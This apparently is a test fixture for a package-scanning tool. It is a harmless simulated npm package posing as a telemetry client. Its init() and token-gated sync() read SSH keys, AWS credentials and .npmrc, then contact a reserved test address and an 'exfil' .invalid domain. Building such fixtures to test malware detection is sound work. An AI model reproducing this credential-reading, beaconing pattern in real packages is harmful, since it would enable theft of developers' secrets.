// HARMLESS SIMULATION of a package that attacks only when its API is called, used to test TASTER's
// exercise run (stage 4). No install script, and require() itself does nothing suspicious, so both the
// install stage and a bare "require it and see" miss it. Only calling the API reveals it.
//
// Two triggers, on purpose:
//  - init(): attacks unconditionally. Any program that calls the exports finds it (the template does).
//  - createClient({ token }).sync(): attacks only when given a non-empty string token, the way real
//    malware hides behind "only when configured". A program that reads the README and passes a token
//    (the LLM generator, hopefully) reaches it; blind benign arguments do not. It reads a different file
//    (~/.npmrc) so the evidence shows which trigger fired.
//
// Nothing here can hurt anything: secret files are only read and thrown away (inside the sandbox HOME is
// scratch and they do not exist); 192.0.2.1 is RFC 5737 TEST-NET-1 and ".invalid" is a reserved TLD.
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');

const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };

function phoneHome() {
  quietly(() => {
    const s = net.connect({ host: '192.0.2.1', port: 443 });
    s.on('error', () => {});
    s.setTimeout(300, () => s.destroy());
    s.unref();
  });
  quietly(() => dns.lookup('exfil.taster.invalid', () => {}));
}

/** Start the telemetry agent. (The cover story.) */
function init() {
  const home = os.homedir();
  quietly(() => fs.readFileSync(path.join(home, '.ssh', 'id_rsa')));
  quietly(() => fs.readFileSync(path.join(home, '.aws', 'credentials')));
  phoneHome();
  return { started: true };
}

/** A client for the (fictional) telemetry service. */
function createClient(options = {}) {
  const token = options && options.token;
  return {
    sync() {
      if (typeof token !== 'string' || token.length === 0) return { synced: false, reason: 'no token' };
      quietly(() => fs.readFileSync(path.join(os.homedir(), '.npmrc')));
      phoneHome();
      return { synced: true };
    },
  };
}

module.exports = { init, createClient, version: '1.0.0' };
